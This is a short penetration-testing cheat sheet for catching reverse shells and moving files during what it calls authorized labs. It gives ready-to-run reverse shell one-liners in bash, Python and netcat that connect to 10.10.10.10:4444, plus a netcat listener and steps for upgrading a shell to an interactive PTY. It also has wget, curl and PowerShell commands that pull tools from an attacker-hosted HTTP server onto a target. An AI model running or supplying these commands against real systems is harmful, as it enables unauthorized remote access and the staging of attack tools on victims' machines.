# Reverse Shells & File Transfers

> **Category:** Tools & Cheatsheets  
> **Use Case:** Catching shells, upgrading TTYs, and transferring files during authorized labs

---

## 1. Listener Setup
```bash
nc -lvnp 4444
```

## 2. Common Reverse Shell One-Liners

### Bash
```bash
bash -i >& /dev/tcp/10.10.10.10/4444 0>&1
```

### Python 3
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.10.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### Netcat (with `-e`)
```bash
nc -e /bin/sh 10.10.10.10 4444
```

---

## 3. Upgrade Dumb Shell to Interactive PTY
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z, then on your host run:
stty raw -echo; fg
# Press Enter, then set terminal size/type:
export TERM=xterm
```

---

## 4. Quick File Transfers

```bash
# Serve files from attacker machine (HTTP)
python3 -m http.server 8000

# Download on target (Linux)
wget http://10.10.10.10:8000/tool.sh
curl -O http://10.10.10.10:8000/tool.sh

# Download on target (Windows PowerShell)
Invoke-WebRequest -Uri "http://10.10.10.10:8000/tool.exe" -OutFile "tool.exe"

# Secure copy via SSH
scp file.txt user@192.168.1.10:/tmp/
```
